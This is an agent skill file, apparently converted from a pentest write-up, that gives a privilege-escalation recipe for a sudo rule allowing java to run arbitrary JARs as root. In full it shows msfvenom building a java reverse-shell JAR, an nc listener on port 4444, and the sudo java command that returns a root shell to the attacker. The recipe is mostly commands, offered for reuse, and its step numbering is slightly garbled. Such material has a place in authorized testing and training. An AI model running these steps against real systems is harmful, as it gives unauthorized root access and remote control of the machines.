---
id: challenge-sudo-java-privilege-escalation-ca6173
name: sudo java privilege escalation
description: If we can execute java command with arbitrary .jar file as root, we can escalate to privileges.
category: pwn
triggers: [sudo java privilege escalation, general, unknown, sudo, java, privilege, escalation]
tools: [netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-6c1439c52c67
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo java privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-6c1439c52c67.json` (`TECH-B8904E0331CD77BC`)
**Source validation:** `imported`

## When to use

- sudo java privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute java command with arbitrary .jar file as root, we can escalate to privileges.

```bash
sudo -l

(root) /usr/bin/java -jar *.jar
```

### 2. 1. Create a JAR File

First, create a custom jar file in local machine. Replace with your local ip address. Then transfer the file to remote machine.

```bash
msfvenom -p java/shell_reverse_tcp LHOST= LPORT=4444 -f jar -o shell.jar
```

### 3. 2. Reverse Shell

In local machine, start a listener. Now execute the java command as root in target machine. We should get a root shell.

```bash
nc -lvnp 4444
```

### 4. 2. Reverse Shell (command 2)

In local machine, start a listener. Now execute the java command as root in target machine. We should get a root shell.

```bash
sudo /usr/bin/java -jar /tmp/shell.jar
```

## Placeholders to review

`LHOST`, `LPORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
